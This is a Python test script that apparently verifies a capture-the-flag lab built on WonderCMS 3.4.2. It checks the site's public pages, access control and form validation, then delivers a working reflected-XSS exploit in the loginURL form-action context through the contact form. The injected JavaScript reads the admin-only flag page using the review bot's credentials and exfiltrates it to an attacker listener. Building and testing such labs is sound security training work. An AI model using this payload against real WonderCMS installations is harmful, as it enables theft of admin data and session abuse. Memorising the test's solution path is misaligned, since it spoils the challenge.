#!/usr/bin/env python3
"""Ordinary learner black-box test: submit a URL, let the target bot visit it,
and receive the admin-only Flag at an attacker-controlled listener.
The attacker container is never given the admin password or target Flag.
"""
from __future__ import annotations

import os
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

TARGET = "http://wondercms-target:8080"
CALLBACK_HOST = "wondercms-attacker"
CALLBACK_PORT = 8081
EXPECTED = os.environ["EXPECTED_FLAG"]
received: list[str] = []


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlsplit(self.path)
        if parsed.path == "/collect":
            values = urllib.parse.parse_qs(parsed.query).get("flag", [])
            if values:
                received.append(values[0])
            self.send_response(204)
            self.end_headers()
            return
        self.send_response(404)
        self.end_headers()

    def log_message(self, fmt, *args):
        pass


print("ATTACKER TEST START", flush=True)
print("Target DNS:", socket.gethostbyname("wondercms-target"), flush=True)
server = ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), Handler)
thread = threading.Thread(target=server.serve_forever, daemon=True)
thread.start()

public_pages = {
    "/": (b"Northbound Press", b"About", b"Submission guidelines", b"Contact"),
    "/about": (b"About Northbound Press", b"Submission guidelines"),
    "/submissions": (b"Submission guidelines", b"What to include", b"Contact the editorial team"),
    "/contact": (b"Contact the editorial team", b"/contact.php"),
    "/contact.php": (b"Tell us about your website", b"Submission guidelines", b"Website", b"Send to editorial"),
}
for path, expected_content in public_pages.items():
    with urllib.request.urlopen(TARGET + path, timeout=8) as response:
        page = response.read()
        assert response.status == 200, (path, response.status)
        for expected in expected_content:
            assert expected in page, (path, expected)
        if path == "/":
            assert b"How to" not in page, "the default WonderCMS menu label must match the seeded page title"
print("PASS: Home, About, Submission Guidelines and Contact routes render with working navigation", flush=True)

for path in ("/review-proof.php", "/data/database.js"):
    try:
        urllib.request.urlopen(TARGET + path, timeout=5)
    except urllib.error.HTTPError as err:
        assert err.code in (403, 404), (path, err.code)
    else:
        raise AssertionError("Anonymous visitor accessed protected resource: " + path)
print("PASS: ordinary visitor can browse and submit; admin-only Flag and CMS database remain private", flush=True)

# Invalid input returns a useful error and keeps the visitor's other entries.
invalid_form = urllib.parse.urlencode({
    "name": "Draft Writer",
    "email": "not-an-email",
    "age": "30",
    "country": "test",
    "website": "https://example.test/book",
}).encode()
invalid_request = urllib.request.Request(TARGET + "/contact.php", data=invalid_form, method="POST")
try:
    urllib.request.urlopen(invalid_request, timeout=8)
except urllib.error.HTTPError as err:
    invalid_page = err.read().decode("utf-8", "replace")
    assert err.code == 400
    assert 'value="Draft Writer"' in invalid_page
    assert 'value="https://example.test/book"' in invalid_page
else:
    raise AssertionError("Invalid contact form submission was accepted")
print("PASS: validation errors preserve the visitor's non-sensitive form entries", flush=True)

# The XSS vector is the original WonderCMS 3.4.2 loginURL form-action context.
# The attacker supplies a URL in the contact form. The target-local bot extracts
# only its path, logs in with its private admin account, and visits that path.
callback = "http://" + CALLBACK_HOST + ":" + str(CALLBACK_PORT) + "/collect?flag="
javascript = (
    "fetch('/review-proof.php',{credentials:'include'})"
    ".then(r=>r.text())"
    ".then(v=>{(new Image()).src='" + callback + "'+encodeURIComponent(v)})"
)
injection = 'loginURL?"></form><script>' + javascript + '</script><form action="'
crafted_path = "/index.php?page=" + urllib.parse.quote(injection, safe="?")
crafted_url = TARGET + crafted_path

print("Submitting crafted URL through contact form", flush=True)
form = urllib.parse.urlencode({
    "name": "Editorial Review",
    "email": "learner@example.test",
    "age": "30",
    "country": "test",
    "website": crafted_url,
}).encode()
request = urllib.request.Request(TARGET + "/contact.php", data=form, method="POST")
with urllib.request.urlopen(request, timeout=8) as response:
    page = response.read().decode("utf-8", "replace")
    assert "submitted" in page.lower(), page[:300]
    assert 'value="learner@example.test"' not in page, "successful submissions should clear the contact form"
print("PASS: crafted reflected-XSS URL accepted through the ordinary contact form", flush=True)

print("Waiting for target-local browser callback", flush=True)
deadline = time.time() + 70
while time.time() < deadline and not received:
    time.sleep(0.5)
server.shutdown()
assert received, "the target-local admin review bot did not exfiltrate a result"
assert received[0].strip() == EXPECTED, "admin browser returned an unexpected value: " + repr(received[0])
print("PASS: in-container admin bot visited the submitted URL; real XSS read admin-only Flag and exfiltrated it", flush=True)
